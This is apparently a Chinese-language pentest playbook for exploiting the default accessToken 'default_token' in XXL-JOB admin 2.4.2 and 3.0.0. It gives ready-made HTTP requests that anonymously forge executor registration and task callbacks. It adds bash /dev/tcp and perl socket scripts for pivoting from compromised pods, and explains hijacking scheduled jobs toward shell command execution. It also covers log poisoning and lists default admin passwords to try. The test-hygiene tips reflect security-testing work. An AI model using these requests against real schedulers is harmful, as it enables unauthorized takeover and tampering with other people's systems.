# XXL-JOB 调度中心 accessToken 默认值 default_token → 匿名伪造执行器注册 / 任务回调

（版本覆盖：2.4.2 与 3.0.0；同一套执行器侧 API，但端点映射面不同，见 §2）

## 0. 前置条件
- 调度中心 `xxl-job-admin` 端口可达。默认 `8080`，也常见反代到 `9000`/80/443/8081/9090；context path 固定 `/xxl-job-admin`。
- 目标**未修改** `xxl.job.accessToken`，仍是框架默认值 `default_token`（Nacos `production` 配置里 `xxl.job.accessToken: default_token` 可直接佐证）。
- **不需要任何登录态、Cookie、后台账号** —— 这是本条与「默认口令 admin/123456 接管」的根本区别，两条是独立暴露面，都要试。
- 内网目标通常无直连路由，需从已控 Pod/跳板发起；无 curl 时用 `bash /dev/tcp` 或 perl `IO::Socket::INET` 手搓 HTTP/1.1（见 §7）。
- 本机有系统代理/TUN 时 curl 必须 `--noproxy '*'`，否则拿到代理挑战页造成假 200。

## 1. Step 0：先定版本（决定后端哪些面存在）
```http
GET /xxl-job-admin/toLogin HTTP/1.0
Host: <SCHEDULER>:9000
```
→ 200，`<title>任务调度中心</title>`，页面 i18n JSON 内 `"admin_version":"2.4.2"`（3.0.0 同理给自己版本号）。

```http
GET /xxl-job-admin/actuator/health HTTP/1.0
```
→ 200 `{"status":"UP"}`（未鉴权暴露时）。

## 2. 版本矩阵：2.4.2 vs 3.0.0（打之前必须知道）

| 端点 | 2.4.2 | 3.0.0 | 说明 |
|---|---|---|---|
| `POST /api/registry` | 支持 | 支持 | 执行器注册，**一发定性点** |
| `POST /api/registryRemove` | 支持 | 支持 | 注销任意注册 |
| `POST /api/callback` | 支持 | 支持 | 调度结果回调 |
| `POST /api/heartbeat` | 未映射 → `{"code":500,"msg":"invalid request, uri-mapping(...) not found."}` | 未映射 | **不能拿它判阴性** |
| `/openapi/job/list`、`/openapi/registry` 等 | 不存在 → 302 → `/xxl-job-admin/toLogin` | 存在 | 别当成 token 改过 |
| `/jobinfo`、`/jobgroup/pageList`、`/jobinfo/pageList`、`/joblog/pageList`、`/joblog/logDetailCat`、`/jobinfo/trigger`、`/jobcode/` | 未登录一律 302 → `/xxl-job-admin/toLogin` | 同类 | 后台面仍要账号，不能顺手拿来用 |

2.4.2 的 `JobApiController` 只映射 `callback` / `registry` / `registryRemove` 三条 `/api/{uri}`（已核对 2.4.2 官方源码），因此 `/api/trigger`、`/api/jobinfo` 一律回 `uri-mapping(...) not found`，这不代表鉴权生效。

## 3. 一发定性：匿名伪造执行器注册

```http
POST /xxl-job-admin/api/registry HTTP/1.0
Host: <SCHEDULER>:9000
Content-Type: application/json;charset=UTF-8
XXL-JOB-ACCESS-TOKEN: default_token

{"registryGroup":"EXECUTOR","registryKey":"probe_r1","registryValue":"http://127.0.0.1:1/"}
```

命中回显：
```json
{"code":200,"msg":null,"content":null}
```

要点：
- `registryValue` 填 `http://127.0.0.1:1/` 这种**一定连不通**的地址，只为证明注册被接受，不产生副作用（注册表有超时摘除）。
- `registryKey` 先用不冲突的随机串定性；确认命中后再决定是否贴着目标真实 appname 打。
- 请求头名 `XXL-JOB-ACCESS-TOKEN`（大小写不敏感），值就是 accessToken 明文。

## 4. 必做对照（否则不能定案）

同一时刻、同一 body，只改认证头：

| 请求 | 回显 | 含义 |
|---|---|---|
| `XXL-JOB-ACCESS-TOKEN: default_token` | `{"code":200,"msg":null,"content":null}` | 命中 |
| `XXL-JOB-ACCESS-TOKEN: wrongtoken` | `{"code":500,"msg":"The access token is wrong.","content":null}` | token 校验确实存在 |
| 不带该头 | `{"code":500,"msg":"The access token is wrong.","content":null}` | 同上 |

判据：**200 与 500 两句同时拿到**才算成立。只有 200 没有对照 → 可能是反向代理/网关无差别回 200，是假阳性。
注意 XXL-JOB 的失败也常是 HTTP 200，判据看 body 里的 `code` 与 `msg`，不要只看状态码。

## 5. 第二面：/api/callback 伪造任务执行结果

```http
POST /xxl-job-admin/api/callback HTTP/1.0
Host: <SCHEDULER>:9000
Content-Type: application/json;charset=UTF-8
XXL-JOB-ACCESS-TOKEN: default_token

[{"logId":999999991,"logDateTim":1795000000000,"handleCode":200,"handleMsg":"probe_cb"}]
```

→ `{"code":200,"msg":null,"content":null}`，`default_token` 同样被接受并**进入业务处理**。
可把任意 `logId` 的调度日志改成成功/失败、写入验证者控制的 `handleMsg`（日志投毒、掩盖真实执行结果）。
验证时用不存在的 `logId`（如 0 或 999999991），避免改动生产日志。

### 5.1 更强的阳性判据：对象体 vs 数组体
`/api/callback` 的 body 在控制器里按 `List<HandleCallbackParam>` 反序列化，因此：
- body = `[]` → `{"code":200,"msg":null,"content":null}`
- body = `[{"logId":0,"logDateTim":0,"handleCode":200,"handleMsg":"probe"}]` → `{"code":200,...}`（logId=0 无对应行，业务层无副作用）
- body = `{}`（JSON 对象）→ `HTTP 200 {"code":500,"msg":"Expected BEGIN_ARRAY but was BEGIN_OBJECT",...}`

拿到 `Expected BEGIN_ARRAY but was BEGIN_OBJECT` 就说明请求真的落进了 JobApiController 的 Gson 反序列化，而不是网关兜底页 —— 比裸 200 更硬的阳性证据，建议作为定性第二步。

## 6. 影响与升面
- **调度劫持面**：`registryKey` 填目标已有执行器的 appname 后，调度中心会把该执行器组下 Cron 任务的 `/run` 请求投到你的 `registryValue`，请求体是完整 `TriggerParam`（含 `executorHandler`、`executorParams`、`glueType`、`glueSource`）——即任务定义与 GLUE 源码的投递面，同时造成任务被投递到验证者而非真实执行器（业务静默失败）。
- **回调污染面**：任意改写调度日志状态与消息。
- **命令执行前置件**：`glueType=GLUE_SHELL` 时 `/run` 里的 `glueSource` 会在接收方被执行——若目标是存活执行器，等同于其容器命令执行（本条只提供投递/伪造通道；执行器侧另见 xxl-job-executor-go 条目）。

## 7. 无 curl 的 pivot

bash /dev/tcp（HTTP/1.0，Content-Length 必须与 body 字节数一致）：
```bash
exec 3<>/dev/tcp/<SCHEDULER>/9000
printf 'POST /xxl-job-admin/api/registry HTTP/1.0\r\nHost: <SCHEDULER>:9000\r\nContent-Type: application/json;charset=UTF-8\r\nXXL-JOB-ACCESS-TOKEN: default_token\r\nContent-Length: 97\r\n\r\n{"registryGroup":"EXECUTOR","registryKey":"probe_r1","registryValue":"http://127.0.0.1:1/"}' >&3
cat <&3
exec 3<&-
```

容器里连 bash 都没有时，perl 手搓（实测路径）：
```bash
perl -MIO::Socket::INET -e '
$b=q({"registryGroup":"EXECUTOR","registryKey":"probe_r1","registryValue":"http://127.0.0.1:1/"});
$s=IO::Socket::INET->new(PeerAddr=>"<SCHEDULER>",PeerPort=>9000,Proto=>"tcp",Timeout=>8) or die $!;
print $s "POST /xxl-job-admin/api/registry HTTP/1.1\r\nHost: <SCHEDULER>:9000\r\nContent-Type: application/json;charset=UTF-8\r\nXXL-JOB-ACCESS-TOKEN: default_token\r\nContent-Length: ".length($b)."\r\nConnection: close\r\n\r\n$b";
while(<$s>){print}'
```

## 8. 失败常见原因
| 现象 | 原因 |
|---|---|
| 返回 HTML / 假 200 JSON | 本机系统代理未关，必须 `--noproxy '*'` 或 `requests trust_env=False` |
| `{"code":500,"msg":"The access token is wrong."}` 连 default_token 也报 | 目标改过 accessToken：转默认口令条目，或从 Nacos/配置中心/`application.properties` 抠真实值 |
| 404 / 空响应 | context path 或版本不对；少了 `/xxl-job-admin` 前缀 |
| `uri-mapping(...) not found` | 打到了该版本不映射的 `/api/{uri}`（2.4.2 只有 callback/registry/registryRemove） |
| `/openapi/*` 302 到 toLogin | 目标是 2.4.2，不存在 3.x OpenAPI，不是 token 问题 |
| 200 但是别的 JSON / 无 `code` 字段 | 打到网关兜底页，先打 `/xxl-job-admin/toLogin` 定指纹 |
| 连接超时 | 内网无路由：换已控 Pod + `/dev/tcp`/perl，或确认端口不是 8080 |

## 9. 阴性对照（同目标上别浪费时间）
- 后台面 `/jobinfo`、`/jobgroup/pageList`、`/jobinfo/pageList`、`/joblog/pageList`、`/joblog/logDetailCat`、`/jobinfo/trigger`、`/jobcode/` 未登录一律 302 → `/xxl-job-admin/toLogin`（2.4.2 实测）。
- 默认口令 `admin/xxl-job`、`admin/admin123`、`admin/admin`、`admin/123456` 在本环境均被拒（`{"code":500,"msg":"账号或密码错误"}`，POST `/xxl-job-admin/login`，`userName=&password=&ifRemember=on` 表单，**无 Set-Cookie**）。
- **伪造会话 Cookie 无效（2.4.2）**：`XXL_JOB_LOGIN_IDENTITY` 是 `hex(JSON)`（JSON 形如 `{"id":1,"username":"admin","password":"<md5>","role":1}`），但 2.4.2 每次请求都拿 Cookie 回库校验用户，伪造/篡改（含 role=0、不存在用户）一律 302 → `/xxl-job-admin/toLogin`。不要在这条路上继续耗时间；后台权限只能靠真实口令或已泄露的真 Cookie。
- 因此本条命中**只到 auth-bypass / 执行器面**：无 admin 会话时不能顺手用 `/jobinfo/trigger` 或 GLUE 落码，除非另拿到后台账号或执行器侧直连。

## 10. 留痕与清理（实测做过）
1. `registryKey` 统一带随机尾巴（如 `probe_<rand>`），`registryValue` 用 `127.0.0.1:1`。
2. 收尾必须 `POST /api/registryRemove` 同一组 body 把 probe 注册删掉，确认 `{"code":200}`。
3. callback 只用 `logId=0` / 不存在的 logId，`handleMsg` 带自己的标记串，事后不改真实日志。
4. 全程串行、间隔 ≥1s，避免与生产执行器心跳/注册互相干扰。